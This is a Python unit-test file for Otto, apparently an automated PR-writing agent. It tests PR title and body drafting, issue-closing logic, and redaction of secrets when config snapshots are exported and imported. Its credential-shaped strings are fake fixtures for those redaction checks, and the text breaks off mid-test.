"""Otto unit tests — workspaces, PRs, review/QA and terminal state.

Shared fixtures and the reason this suite is split by layer: test_support.py.
"""
import copy
import inspect
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from unittest import mock
import api_auth
import audit
import chats
import config
import conventions
import engine
import estop
import file_safety
import gateway
import intents
import judging
import knowledge
import policy
import registry
import repos
import runbooks
import scheduler
import test_support
import ui
import workspace
import workstreams

try:                                       # the Temporal layer — absent under a bare python3
    import activities   # noqa: F401 - the import IS the probe; deleting it strands _HAS_TEMPORAL True
    import workflows    # noqa: F401 - and every Temporal test then fails instead of self-skipping
    _HAS_TEMPORAL = True
except Exception:  # noqa: BLE001
    _HAS_TEMPORAL = False

from test_support import setUpModule  # noqa: F401 - unittest calls it per module
from test_support import server_src
from test_support import (_Cap, _FAKE_MCP_SERVER, _cap_stub, _fake_embed, _patched_registry_dirs, _storage_hammer, ui_src, workflow_src)  # noqa: F401


class PrCopyTests(unittest.TestCase):
    """PR title/body for repo-mode's draft PR (engine.pr_copy): a drafted conventional title
    with the raw request as a fallback that must never block the PR (PR #199's title was the
    verbatim request, composer chatter included)."""

    def _stub(self, reply=None, raises=False):
        import gateway
        orig = gateway.complete

        def fake(task, prompt):
            if raises:
                raise OSError("tier down")
            return reply
        gateway.complete = fake
        self.addCleanup(setattr, gateway, "complete", orig)

    def test_drafted_title_and_result_body(self):
        self._stub("Pin temporalio SDK and Temporal CLI versions")
        out = engine.pr_copy("Pick a good candidate to work on. Use the otto-dev local repo",
                             summary="Pinned temporalio==1.30.0 and the CLI to 1.8.0.")
        self.assertEqual(out["title"], "Pin temporalio SDK and Temporal CLI versions")
        self.assertIn("Pinned temporalio==1.30.0", out["body"])
        self.assertIn("_Automated by Otto for request:_", out["body"])

    def test_a_long_request_is_never_cut_mid_word_in_the_body(self):
        # vllm#65: the request carried an investigation, and a bare [:300] ended the body on
        # "What you need to do — In the".
        self._stub("Fix gateway-503 slide_by")
        req = ("The latest New Relic alerts we deploy are failing. This is the investigation, "
               "pls fix it\n\n" + "What you need to do — In the stg build log " * 40 + "END")
        body = engine.pr_copy(req, summary="S " * 4000)["body"]
        self.assertIn("pls fix it\n\n<details><summary>Full request</summary>", body)
        self.assertIn("END\n\n</details>", body)
        self.assertIn("S … _(truncated)_\n\n---", body)

    def test_a_short_request_has_no_details_block(self):
        self._stub("Pin versions")
        body = engine.pr_copy("Pin the versions", summary="Done.")["body"]
        self.assertTrue(body.endswith("_Automated by Otto for request:_ Pin the versions"))

    def test_the_body_is_redacted_and_drops_the_carried_conversation(self):
        import contracts
        self._stub("Fix it")
        req = ("Fix the alert\nuse ghp_0123456789abcdefghijABCDEFGHIJ0123\n\n"
               + contracts.CARRIED_CONTEXT_MARK + "\nsomeone's private DM")
        self._stub("x")  # too short: the raw-request fallback is the title
        out = engine.pr_copy(req)
        body = out["body"]
        self.assertNotIn("ghp_0123456789", out["title"])
        self.assertNotIn("ghp_0123456789", body)
        self.assertNotIn("private DM", body)
        out = engine.pr_copy(contracts.CARRIED_CONTEXT_MARK + "\nsomeone's private DM")
        self.assertNotIn("private DM", out["title"] + out["body"])

    def test_a_fresh_pr_drafts_its_body_from_the_whole_request_not_the_title(self):
        # The title is request[:120]; drafting the body from it was vllm#65's real cut.
        self.assertIn('"plan": self._plan, "request": request,', workflow_src())
        self.assertIn('engine.pr_copy(payload.get("request") or payload.get("title") or "",',
                      inspect.getsource(activities))

    def test_a_supervisor_abort_summary_never_becomes_the_pr_description(self):
        # The result of a run whose LAST attempt was killed is just the abort sentinel — using
        # it to draft the title/body presents the failure as the change itself (PR #68's title
        # became "Check platform#358 merge status before implementation", the abort reason
        # verbatim, even though the branch held real, unrelated committed work).
        req = "Convert infra alert deploys to one-click cicd:deploy builds"
        self._stub("this reply must never be reached")
        seen_prompts = []
        import gateway
        orig = gateway.complete
        def fake(task, prompt):
            seen_prompts.append(prompt)
            return req
        gateway.complete = fake
        self.addCleanup(setattr, gateway, "complete", orig)
        out = engine.pr_copy(req, summary="(aborted by supervisor: check platform#358 first)")
        self.assertNotIn("What the change did:", seen_prompts[0])
        self.assertNotIn("aborted by supervisor", out["body"])
        self.assertIn("_Automated by Otto for request:_", out["body"])

    def test_a_local_runtime_death_never_becomes_the_pr_copy(self):
        # bobo#39, live: four local attempts died on the turn budget, so `result` was
        # "(local runtime hit the 120-turn budget)". It reached the BODY verbatim and, through
        # the title drafter, the TITLE ("Optimize g measurement to stay under 120-turn budget") —
        # Otto's own runtime limit described to the PR's reader as the change on the branch.
        req = "Work on the tickets of this board in order"
        seen = []
        import gateway
        orig = gateway.complete
        def fake(task, prompt):
            seen.append(prompt)
            return "Measure every g against the reference weight"
        gateway.complete = fake
        self.addCleanup(setattr, gateway, "complete", orig)
        for sentinel in ("(local runtime hit the 120-turn budget)",
                         "(local runtime error: connection reset)",
                         "(local runtime: model has no base_url)"):
            seen.clear()
            out = engine.pr_copy(req, summary=sentinel)
            self.assertNotIn("What the change did:", seen[0], sentinel)
            self.assertNotIn("local runtime", out["body"], sentinel)
            self.assertNotIn("turn budget", out["body"], sentinel)

    def test_an_errored_attempt_is_dropped_even_when_it_is_not_sentinel_shaped(self):
        # The structural guard. `claude_cli` hands back a raw stderr TAIL as `result` on a
        # harness death, which no prefix list can ever recognise — so the workflow's own
        # `is_error` flag rides in and decides, with the prefix list only backstopping it.
        req = "Work on the tickets of this board in order"
        seen = []
        import gateway
        orig = gateway.complete
        def fake(task, prompt):
            seen.append(prompt)
            return "Draft a title from the request alone"
        gateway.complete = fake
        self.addCleanup(setattr, gateway, "complete", orig)
        tail = "Traceback (most recent call last):\n  File \"cli.js\", line 9\nOOM killed"
        out = engine.pr_copy(req, summary=tail, summary_is_error=True)
        self.assertNotIn("What the change did:", seen[0])
        self.assertNotIn("OOM killed", out["body"])
        self.assertNotIn("Traceback", out["body"])

    def test_the_workflow_threads_is_error_into_the_pr_copy_activity(self):
        # The flag is only worth having if it actually travels: workflow -> finalize_workspace
        # payload -> engine.pr_copy. A grep guard, because the three hops live in three files
        # and a dropped one is invisible (the PR still opens, just with the failure as its copy).
        wf = workflow_src()
        self.assertIn('"summary_is_error": bool(is_error)', wf)
        self.assertIn('is_error=bool(out.get("is_error"))', wf)
        acts = pathlib.Path("activities.py").read_text()
        self.assertIn('summary_is_error=bool(payload.get("summary_is_error"))', acts)

    def test_garbage_or_error_falls_back_to_request(self):
        req = "Pick a good candidate to work on from the otto issues"
        self._stub("ok")                                   # too short to be a title
        self.assertEqual(engine.pr_copy(req)["title"], req[:120])
        self._stub(raises=True)                            # gateway down -> never blocks the PR
        self.assertEqual(engine.pr_copy(req)["title"], req[:120])

    def test_parse_strips_reasoning_and_quotes(self):
        t = engine._parse_pr_title("<think>hmm a title</think>\n\"Fix the flaky retry logic\"",
                                   "fallback title")
        self.assertEqual(t, "Fix the flaky retry logic")


class PrIssueAndCommitCopyTests(unittest.TestCase):
    """A fresh PR closes the issue its request LINKS (`workspace.closing_line`), and a push to
    an existing PR commits under a drafted title, never the raw request (#200 carries three
    commits titled "Work on this ticket <url>", and #198 stayed open, so #201 redid it)."""

    def test_a_linked_issue_in_the_prs_own_repo_is_closed(self):
        req = "Work on this ticket https://github.com/wonkylabz/otto/issues/198"
        self.assertEqual(workspace.closing_line(req, "https://github.com/wonkylabz/otto.git"),
                         "Closes #198")
        self.assertEqual(workspace.closing_line(req, "git@github.com:WonkyLabz/Otto.git"),
                         "Closes #198")

    def test_another_repos_issue_or_a_bare_mention_closes_nothing(self):
        other = "Port https://github.com/acme/platform/issues/12 here"
        self.assertIsNone(workspace.closing_line(other, "https://github.com/wonkylabz/otto"))
        self.assertIsNone(workspace.closing_line("like the one in #480",
                                                 "https://github.com/wonkylabz/otto"))
        self.assertIsNone(workspace.closing_line(
            "https://github.com/wonkylabz/otto/issues/198", None))

    def test_only_the_askers_own_words_and_an_acted_on_link_close(self):
        import contracts
        import slack
        origin, url = "https://github.com/wonkylabz/otto", "https://github.com/wonkylabz/otto/issues/"
        # A mention is not the task — a comparison, a negation, or a longer task naming it.
        self.assertIsNone(workspace.closing_line(f"Add retries, same pattern as {url}480", origin))
        self.assertIsNone(workspace.closing_line(f"Add a cache layer like we do in {url}3", origin))
        self.assertIsNone(workspace.closing_line(f"do not fix {url}7 yet", origin))
        self.assertIsNone(workspace.closing_line(
            f"Refactor the HTTP client into its own module and fix {url}7", origin))
        self.assertEqual(workspace.closing_line(f"Please fix {url}7", origin), "Closes #7")
        # Two issues: which one the PR finishes is a guess.
        self.assertIsNone(workspace.closing_line(f"Fix {url}1 and {url}2", origin))
        # A link only in the carried conversation was never this run's task.
        carried = f"Add retries{contracts.CARRIED_CONTEXT_MARK}fix {url}57"
        self.assertIsNone(workspace.closing_line(carried, origin))
        # Slack: an earlier message's link is context; the sender's own link is the task.
        head = slack._USER_FRAMING + '\n\n"""\n'
        earlier = f'{slack._EARLIER_LEAD}:\n- fix {url}57'
        self.assertIsNone(workspace.closing_line(head + 'Add retries\n"""' + earlier, origin))
        self.assertEqual(workspace.closing_line(head + f'fix {url}9\n"""' + earlier, origin),
                         "Closes #9")

    def test_a_board_tickets_own_issue_closes_whatever_its_request_embeds(self):
        # A board request embeds the whole ticket body, which closing_line rightly refuses, so
        # every board PR left its issue open after the merge (truco#20 / #26).
        origin = "https://github.com/msosas/truco.git"
        ticket = {"kind": "github_issue", "repo": "msosas/truco", "number": 20}
        self.assertEqual(workspace.issue_closing_line(ticket, origin), "Closes #20")
        self.assertIsNone(workspace.issue_closing_line(dict(ticket, repo="acme/other"), origin))
        self.assertIsNone(workspace.issue_closing_line({"kind": "slack", "number": 20}, origin))
        self.assertIsNone(workspace.issue_closing_line(None, origin))

    def test_finalize_appends_the_close_to_a_fresh_pr_only(self):
        req = "Work on this ticket https://github.com/wonkylabz/otto/issues/198"
        seen = []
        with mock.patch.object(workspace, "_git_origin",
                               return_value="https://github.com/wonkylabz/otto.git"), \
                mock.patch.object(workspace, "_finalize",
                                  side_effect=lambda *a, **k: seen.append(k["body"]) or {}), \
                mock.patch.object(workspace, "post_plan"):
            workspace.finalize("wf-x", body="Body.", request=req)
            workspace.finalize("wf-x", body=None, request=req, existing_pr=True)
        self.assertEqual(seen, ["Closes #198\n\nBody.", None])

    def _finalize_activity(self, payload, dirty=True):
        got, drafted = {}, []
        with mock.patch.object(engine, "pr_copy",
                               side_effect=lambda *a, **k: drafted.append(a) or
                               {"title": "Floor the gate thread", "body": "B"}), \
                mock.patch.object(workspace, "_dirty", return_value=dirty), \
                mock.patch.object(workspace, "finalize",
                                  side_effect=lambda run_id, **k: got.update(k) or {}):
            activities.finalize_workspace(payload)
        return got, drafted

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_an_existing_pr_commits_under_the_drafted_title(self):
        got, _ = self._finalize_activity({"run_id": "wf-x", "existing_pr": True,
                                          "title": "Work on this ticket <url>",
                                          "summary": "Floored it."})
        self.assertEqual(got["title"], "Floor the gate thread")
        self.assertIsNone(got["body"])

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_a_clean_existing_pr_tree_drafts_nothing(self):
        _, drafted = self._finalize_activity({"run_id": "wf-x", "existing_pr": True,
                                              "title": "t"}, dirty=False)
        self.assertEqual(drafted, [])

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_a_walled_run_pushes_nothing_and_opens_no_pr(self):
        # zero-marketing#12: the usage limit stopped the attempt mid-work and finalize still
        # opened a PR of the half-done tree, red CI and all.
        with mock.patch.object(workspace, "finalize") as fin, \
                mock.patch.object(engine, "pr_copy") as copy:
            out = activities.finalize_workspace({"run_id": "gh-issue-4", "title": "t",
                                                 "walled": True})
        fin.assert_not_called()
        copy.assert_not_called()
        self.assertFalse(out["pushed"])
        self.assertIsNone(out["pr_url"])

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_a_board_runs_fresh_pr_closes_the_cards_earlier_ones(self):
        import board
        issue = {"kind": "github_issue", "repo": "o/r", "number": 4}
        opened = {"pr_url": "https://x/16", "branch": "otto/gh-issue-4-o-r-r1"}
        with mock.patch.object(engine, "pr_copy", return_value={"title": "t", "body": "b"}), \
                mock.patch.object(workspace, "finalize", return_value=opened), \
                mock.patch.object(board, "close_superseded") as sup:
            activities.finalize_workspace({"run_id": "gh-issue-4-o-r-r1", "issue": issue})
            sup.assert_called_once_with("o/r", 4, "otto/gh-issue-4-o-r-r1", "https://x/16")
            sup.reset_mock()
            # A push to an EXISTING PR opens nothing, so it supersedes nothing.
            with mock.patch.object(workspace, "_dirty", return_value=False):
                activities.finalize_workspace({"run_id": "gh-issue-4-o-r-r1", "issue": issue,
                                               "existing_pr": True, "branch": "b"})
            sup.assert_not_called()

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_a_swarm_part_never_closes_the_shared_issue(self):
        got, _ = self._finalize_activity({"run_id": "web-abc-s2", "title": "t"})
        self.assertFalse(got["close_issue"])
        got, _ = self._finalize_activity({"run_id": "web-abc", "title": "t"})
        self.assertTrue(got["close_issue"])

    def test_a_long_pr_body_keeps_its_closing_line(self):
        seen = []
        ticket = {"kind": "github_issue", "repo": "wonkylabz/otto", "number": 20}
        with mock.patch.object(workspace, "_git_origin",
                               return_value="https://github.com/wonkylabz/otto.git"), \
                mock.patch.object(workspace, "_finalize",
                                  side_effect=lambda *a, **k: seen.append(k["body"]) or {}), \
                mock.patch.object(workspace, "post_plan"):
            workspace.finalize("gh-issue-20", body="x" * 9000, issue=ticket)
        self.assertTrue(seen[0].startswith("Closes #20\n\n"))   # survives the 4000 cut

    def test_a_close_is_skipped_when_the_caller_says_so(self):
        req = "Work on this ticket https://github.com/wonkylabz/otto/issues/198"
        seen = []
        with mock.patch.object(workspace, "_git_origin",
                               return_value="https://github.com/wonkylabz/otto.git"), \
                mock.patch.object(workspace, "_finalize",
                                  side_effect=lambda *a, **k: seen.append(k["body"]) or {}), \
                mock.patch.object(workspace, "post_plan"):
            workspace.finalize("wf-x-s1", body="Body.", request=req, close_issue=False)
        self.assertEqual(seen, ["Body."])

    def test_a_delegated_run_closes_on_the_askers_words_not_the_frontmans(self):
        import contracts
        url = "https://github.com/wonkylabz/otto/issues/12"
        seen = []
        with mock.patch.object(workspace, "_git_origin",
                               return_value="https://github.com/wonkylabz/otto.git"), \
                mock.patch.object(workspace, "_finalize",
                                  side_effect=lambda *a, **k: seen.append(k["body"]) or {}), \
                mock.patch.object(workspace, "post_plan"):
            delegated = f"Fix {url}" + contracts.DELEGATED_FRAMING
            # The asker's words don't make it the task; and without them (an untrusted asker,
            # a needs-you retry) the frontman's wording never closes anything.
            workspace.finalize("wf-x-d1", body="B", request=delegated,
                               asker_text="like the fix we did for issue 12")
            workspace.finalize("web-retry", body="B", request=delegated)
            workspace.finalize("wf-x-d1", body="B", request=delegated, asker_text=f"fix {url}")
        self.assertEqual(seen, ["B", "B", "Closes #12\n\nB"])
        self.assertIn('"asker_text": self._asker_text', workflow_src())

    def test_fix_rounds_and_resumes_draft_their_commit_from_their_own_result(self):
        src = workflow_src()
        self.assertIn('"summary": (fix.get("result") or "")[:8000]', src)
        self.assertIn('"summary_is_error": bool(fix.get("is_error"))', src)
        self.assertIn('"summary": (result or "")[:8000],\n'
                      '                     "summary_is_error": bool(out.get("is_error"))', src)


class SnapshotTests(unittest.TestCase):
    """The portable config snapshot (#166): a whole install carried to another. Each machine is a
    fresh `redirect_live_state()` temp dir; every side effect that would reach Temporal, git or
    the network is a recorded stub."""

    # Real vendor formats (memory-privacy.md) — a fixture shaped to a regex proves nothing.
    ANT = "sk-ant-api03-AbCdEf1234567890_abcdefghijklmnopqrstuvwxyzABCDEFGH-xyzQRS"
    PROJ = "sk-proj-AbCdEf1234567890abcdefghijKLMNOPQRSTUVWXYZ0123456789"
    AKIA = "AKIAIOSFODNN7EXAMPLE"          # matches the env-var NAME shape: must still not travel
    GHP = "ghp_1234567890abcdefghijABCDEFGHIJ123456"
    URL = "https://github.com/o/api.git"

    def setUp(self):
        import board
        import pr_review
        import slack
        import slack_socket
        import snapshot
        self.snapshot = snapshot
        self.synced, self.cloned = [], []
        self._saved = [(scheduler, "available"), (scheduler, "sync_paused"), (repos, "ensure"),
                       (repos, "origin_of"), (slack, "reconcile_schedule"),
                       (board, "reconcile_schedule"), (pr_review, "reconcile_schedule"),
                       (slack_socket, "reconcile"), (gateway, "embed")]
        self._saved = [(m, a, getattr(m, a)) for m, a in self._saved]
        self.temporal = True
        scheduler.available = lambda: self.temporal
        scheduler.sync_paused = lambda rid, rb: self.synced.append(rid)
        repos.ensure = lambda url, depth=1: (self.cloned.append(url), (None, ""))[1]
        repos.origin_of = lambda path: None
        for m in (slack, board, pr_review):
            m.reconcile_schedule = lambda: "ok"
        slack_socket.reconcile = lambda cfg=None: "ok"
        gateway.embed = lambda *a, **k: None
        os.environ.pop("SNAP_VLLM_KEY", None)
        self.addCleanup(os.environ.pop, "SNAP_VLLM_KEY", None)

    def tearDown(self):
        for m, a, v in self._saved:
            setattr(m, a, v)
        test_support.redirect_live_state()

    def _machine(self):
        return test_support.redirect_live_state()

    def _seed(self):
        import board
        import events
        import policy
        import pr_review
        import slack
        import slack_triggers
        self._machine()
        os.environ["SNAP_VLLM_KEY"] = "resolved-on-this-box"
        config.save_settings({"max_attempts": 5})
        policy.save_custom_caps([{"name": "triager", "description": "d", "risk": "read",
                                  "prompt": "triage it"}])
        policy.save_mcp_defs({"gh": {"command": "npx", "args": ["gh-mcp"], "confirmed": True,
                                     "env": {"GITHUB_TOKEN": self.GHP}}})
        policy.save({"capabilities": {"sre-minion": {"enabled": False, "mcp": ["gh"]}},
                     "mcps": {"gh": {"enabled": False, "notes": "EU account only"}}})
        gateway._mutate(lambda cfg: (
            cfg["endpoints"].extend([
                {"name": "Acme Dev", "kind": "local", "base_url": "http://gpu:8000/v1",
                 "api_key_env": self.ANT, "headers": {"X-Api-Key": self.PROJ}},
                {"name": "Named", "kind": "local", "base_url": "http://n:8000/v1",
                 "api_key_env": "SNAP_VLLM_KEY"},
                {"name": "Aws", "kind": "hosted", "base_url": "http://a/v1", "api_key_env": self.AKIA}]),
            cfg["pool"].append({"name": "qwen", "provider": "openai", "model": "qwen3",
                                "endpoint": "Acme Dev"}),
            cfg["assign"].update(routing="qwen"), cfg["cap_exec"].update({"qa-tester": "qwen"}),
            # A DELETED default row: B's fresh default pool still has it, and must lose it.
            cfg.update(pool=[m for m in cfg["pool"] if m["name"] != "claude-haiku"])))
        engine.add_behavior("always run the tests before opening a PR", "global")
        knowledge.add_document("runbook", f"restart the frobnicator gently. key {self.ANT}", "paste")
        registry.add_project(url=self.URL)
        registry.set_project_instructions(registry.projects()[0], "use tabs")
        self.cron_id, _ = runbooks.add({"name": "nightly", "request": "sweep", "cron": "0 9 * * *"})
        self.demand_id, _ = runbooks.add({"name": "adhoc", "request": "look"})
        runbooks.set_order([self.demand_id, self.cron_id])
        slack.save({"enabled": True, "bot_enabled": True, "allow_users": ["U01"],
                    "bot_allow_users": ["U02"]})
        slack_triggers.save_rules([{"channels": ["C1"], "bots": ["B1"], "template": "fix {text}"}])
        events.save_rules([{"source": "newrelic", "template": "look at {title}"}])
        pr_review.save({"enabled": True, "repos": ["o/api"]})
        board.save({"enabled": True, "project": "o/7"})
        return self.snapshot.export()

    def _import(self, snap, mode="merge"):
        plan = self.snapshot.preview(snap, mode)
        return plan, self.snapshot.apply(snap, mode, plan["fingerprint"])

    def _state(self):
        return {n: copy.deepcopy(s.local()) for n, s in self.snapshot.SECTIONS.items()}

    def test_a_fresh_install_ends_up_matching_the_source(self):
        import board
        import events
        import pr_review
        import slack
        import slack_triggers
        snap = self._seed()
        self._machine()
        self._import(snap)
        self.assertEqual([], [(c["section"], c["key"], c["action"]) for c in
                              self.snapshot.preview(snap, "replace")["changes"]],
                         "a replace preview right after the import must be empty: B matches A")
        self.assertEqual(config.setting("max_attempts"), 5)
        self.assertEqual(registry._project_entries(),
                         [{"url": self.URL, "path": "", "instructions": "use tabs", "verify": ""}])
        self.assertEqual(self.cloned, [self.URL])
        qwen = next(m for m in gateway.load()["pool"] if m["name"] == "qwen")
        self.assertEqual((qwen["endpoint"], qwen["base_url"]), ("Acme Dev", "http://gpu:8000/v1"))
        self.assertEqual(gateway.load()["assign"]["routing"], "qwen")
        self.assertEqual([p["rule"] for p in engine.behaviors()],
                         ["always run the tests before opening a PR"])
        self.assertEqual(runbooks.order(), [self.demand_id, self.cron_id])
        # Nothing imported can start work by itself.
        self.assertEqual(self.synced, [self.cron_id])            # created PAUSED, the only way
        self.assertFalse(slack.load()["enabled"] or slack.load()["bot_enabled"])
        self.assertFalse(board.load()["enabled"] or pr_review.load()["enabled"])
        self.assertFalse(slack_triggers.any_active())
        self.assertFalse(any(events.rule_enabled(r) for r in events.load_rules()))
        self.assertFalse(policy.mcp_defs()["gh"]["confirmed"])

    def test_the_export_carries_no_literal_key(self):
        text = json.dumps(self._seed())
        for key in (self.ANT, self.PROJ, self.AKIA, self.GHP, "resolved-on-this-box"):
            self.assertNotIn(key, text)
        snap = json.loads(text)["sections"]["models"]
        self.assertEqual(snap["endpoint:Named"]["api_key_env"], "SNAP_VLLM_KEY")  # a NAME travels
        self.assertEqual(snap["endpoint:Acme Dev"]["api_key_env"], "")
        self.assertEqual(snap["endpoint:Acme Dev"]["headers"], {"X-Api-Key": ""})
        self.assertEqual(snap["endpoint:Aws"]["api_key_env"], "")

    def test_the_import_names_every_secret_it_could_not_carry(self):
        snap = self._seed()
        self._machine()
        os.environ.pop("SNAP_VLLM_KEY")
        need = {(s["for"], s["what"], s["name"]) for s in self.snapshot.preview(snap)["secrets"]}
        self.assertLessEqual({("endpoint Acme Dev", "API key (not exported)", ""),
                              ("endpoint Acme Dev", "header X-Api-Key (not exported)", ""),
                              ("endpoint Named", "env var", "SNAP_VLLM_KEY"),
                              ("MCP server gh", "env value (Admin → MCP servers)", "GITHUB_TOKEN")},
                             need)

    def test_replace_changes_only_what_the_preview_showed(self):
        snap = self._seed()
        self._machine()
        config.save_settings({"max_attempts": 2, "supervise": False})
        engine.add_behavior("never touch prod", "global")
        runbooks.add({"name": "local-only", "request": "x"})
        before = self._state()
        plan, _ = self._import(snap, "replace")
        shown = {(c["section"], c["key"]) for c in plan["changes"] if c["action"] != "keep"}
        after = self._state()
        changed = {(n, k) for n in before for k in set(before[n]) | set(after[n])
                   if before[n].get(k) != after[n].get(k)}
        self.assertEqual(shown, changed)
        self.assertIn(("settings", "supervise", "remove"),
                      {(c["section"], c["key"], c["action"]) for c in plan["changes"]})

    def test_merge_never_overwrites_a_local_choice(self):
        snap = self._seed()
        self._machine()
        config.save_settings({"max_attempts": 2})
        policy.save_custom_caps([{"name": "triager", "description": "mine", "risk": "write",
                                  "prompt": "p"}])
        plan, _ = self._import(snap)
        kept = {(c["section"], c["key"]) for c in plan["changes"] if c["action"] == "keep"}
        self.assertLessEqual({("settings", "max_attempts"), ("capabilities", "triager")}, kept)
        self.assertEqual(config.setting("max_attempts"), 2)
        self.assertEqual(policy.custom_caps()[0]["description"], "mine")

    def test_a_blank_secret_in_the_snapshot_never_wipes_the_local_one(self):
        snap = self._seed()
        self._machine()
        gateway._mutate(lambda cfg: cfg["endpoints"].append(
            {"name": "Acme Dev", "kind": "local", "base_url": "http://old/v1", "api_key_env": "lit"}))
        self._import(snap, "replace")
        ep = next(e for e in gateway.load()["endpoints"] if e["name"] == "Acme Dev")
        self.assertEqual((ep["base_url"], ep["api_key_env"]), ("http://gpu:8000/v1", "lit"))

    def test_apply_refuses_a_plan_that_changed_since_its_preview(self):
        snap = self._seed()
        self._machine()
        plan = self.snapshot.preview(snap, "replace")
        config.save_settings({"max_attempts": 9})
        with self.assertRaises(self.snapshot.StaleSnapshotPreview):
            self.snapshot.apply(snap, "replace", plan["fingerprint"])
        self.assertEqual(runbooks.load(), {})                    # nothing was written

    def test_a_cron_is_not_imported_when_it_cannot_be_created_paused(self):
        """Stored without its paused schedule, startup `reconcile` would recreate it UNPAUSED."""
        snap = self._seed()
        self._machine()
        self.temporal = False
        plan, _ = self._import(snap)
        c = next(c for c in plan["changes"] if c["key"] == self.cron_id)
        self.assertEqual(c["action"], "keep")
        self.assertIn("Temporal", c["reason"])
        self.assertNotIn(self.cron_id, runbooks.load())
        self.assertIn(self.demand_id, runbooks.load())

    def test_a_cron_whose_paused_schedule_fails_is_not_stored(self):
        snap = self._seed()
        self._machine()

        def boom(rid, rb):
            raise RuntimeError("temporal went away")
        scheduler.sync_paused = boom
        _, summary = self._import(snap)
        self.assertNotIn(self.cron_id, runbooks.load())
        self.assertTrue(any("not imported" in s for s in summary["status"]))

    def test_the_preview_masks_the_local_credentials_it_compares_against(self):
        snap = self._seed()
        self._machine()
        gateway._mutate(lambda cfg: cfg["endpoints"].append(
            {"name": "Acme Dev", "kind": "local", "base_url": "http://old/v1",
             "api_key_env": self.ANT}))
        self.assertNotIn(self.ANT, json.dumps(self.snapshot.preview(snap, "replace")))

    def test_the_preview_masks_a_name_shaped_literal_too(self):
        snap = self._seed()
        self._machine()
        policy.save_mcp_defs({"gh": {"command": "npx", "args": ["x"], "env": {"K": self.AKIA}}})
        self.assertNotIn(self.AKIA, json.dumps(self.snapshot.preview(snap, "replace")))

    def test_replace_converges_on_a_hand_edited_snapshot(self):
        snap = self._seed()
        snap["sections"]["slack_triggers"] = {"renamed": r for r in
                                               snap["sections"]["slack_triggers"].values()}
        snap["sections"]["event_rules"] = {"x": r for r in snap["sections"]["event_rules"].values()}
        snap["sections"]["knowledge"]["settings"]["embed_model"] = None
        self._machine()
        knowledge.set_settings(embed_model="local-embed")
        self._import(snap, "replace")
        self.assertEqual([], self.snapshot.preview(snap, "replace")["changes"])

    def test_a_knowledge_update_that_fails_keeps_the_old_doc(self):
        snap = self._seed()
        self._machine()
        knowledge.add_document("runbook", "the local version", "paste")
        with mock.patch.object(knowledge, "add_document", side_effect=RuntimeError("embed down")):
            _, summary = self._import(snap, "replace")
        self.assertEqual([d["title"] for d in knowledge.documents()], ["runbook"])
        self.assertEqual(summary["failed"], ["knowledge"])
        self.assertIn(self.cron_id, runbooks.load())            # later sections still applied

    def test_a_path_only_project_travels_by_its_origin(self):
        self._machine()
        path = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, path, ignore_errors=True)
        registry.save_projects([{"path": path, "instructions": "x"}])
        repos.origin_of = lambda p: "git@github.com:o/api.git"
        self.assertEqual(self.snapshot.export()["sections"]["projects"],
                         {self.URL: {"url": self.URL, "instructions": "x"}})

    def test_a_pre_snapshot_profile_is_refused_with_a_way_forward(self):
        self._machine()
        with self.assertRaisesRegex(ValueError, "re-export"):
            self.snapshot.preview({"otto_profile": 1, "bundle": {}})
        with self.assertRaises(ValueError):
            self.snapshot.preview({"something": "else"})


class SnapshotWiringTests(unittest.TestCase):
    def test_the_ui_applies_only_the_plan_it_previewed(self):
        src = ui_src()
        self.assertIn('"/api/profile/preview"', src)
        self.assertIn("expect:plan.fingerprint", src)

    def test_no_section_keeps_per_call_state_on_itself(self):
        """SECTIONS are singletons in a threaded server: two concurrent previews would mix notes."""
        import ast
        import snapshot
        tree = ast.parse(inspect.getsource(snapshot))
        writes = [f"{n.lineno}" for n in ast.walk(tree)
                  if isinstance(n, (ast.Assign, ast.AugAssign))
                  for t in (n.targets if isinstance(n, ast.Assign) else [n.target])
                  if isinstance(t, ast.Attribute) and isinstance(t.value, ast.Name)
                  and t.value.id == "self"]
        self.assertEqual([], writes, "per-call notes belong in ctx")

    def test_the_routes_exist_and_a_stale_or_missing_fingerprint_is_refused(self):
        import server
        import snapshot
        self.assertIn("/api/profile/preview", server._POST_ROUTES)
        test_support.redirect_live_state()
        snap = {"otto_profile": snapshot.VERSION, "sections": {"settings": {"max_attempts": 4}}}
        with self.assertRaises(snapshot.StaleSnapshotPreview):
            snapshot.apply(snap, "merge", "")
        self.assertNotEqual(config.setting("max_attempts"), 4)


class SnapshotSectionPickTests(unittest.TestCase):
    """Export can carry only some sections; an import leaves the absent ones untouched."""

    def test_every_section_has_a_picker_label(self):
        import snapshot
        self.assertEqual(set(snapshot.SECTIONS), set(snapshot.LABELS))

    def test_a_partial_export_carries_only_the_picked_sections(self):
        import snapshot
        test_support.redirect_live_state()
        snap = snapshot.export(["runbooks", "event_rules"])
        self.assertEqual({"runbooks", "event_rules"}, set(snap["sections"]))
        self.assertEqual(set(snapshot.SECTIONS), set(snapshot.export()["sections"]))
        for bad in (["nope"], []):
            with self.assertRaises(ValueError):
                snapshot.export(bad)

    def test_replacing_from_a_partial_snapshot_removes_nothing_it_lacks(self):
        import snapshot
        test_support.redirect_live_state()
        config.save_settings({"max_attempts": 4})
        plan = snapshot.preview(snapshot.export(["runbooks"]), "replace")
        self.assertEqual([], [c for c in plan["changes"] if c["section"] != "runbooks"])

    def test_the_ui_asks_which_sections_and_the_route_reads_them(self):
        src, srv = ui_src(), server_src()
        self.assertIn('"/api/profile/sections"', src)
        self.assertIn('"?sections="', src)
        self.assertIn('"/api/profile/sections"', srv)
        self.assertIn('get("sections")', srv)


class SnapshotStoreClassificationTests(unittest.TestCase):
    """One source of truth for what a snapshot carries: every data/ store is EXPORTED or RUNTIME.
    Rides `_DATA_STORES`, which `LiveStoreIsolationTests` ratchets against the source."""

    def test_every_data_store_is_classified_exactly_once(self):
        import snapshot
        names = {os.path.basename(rel) for _, _, rel in test_support._DATA_STORES}
        names |= {os.path.basename(p) for p in (config._settings_path(), runbooks.store_path(),
                                                runbooks.order_path(), estop.path(),
                                                api_auth.directory())}
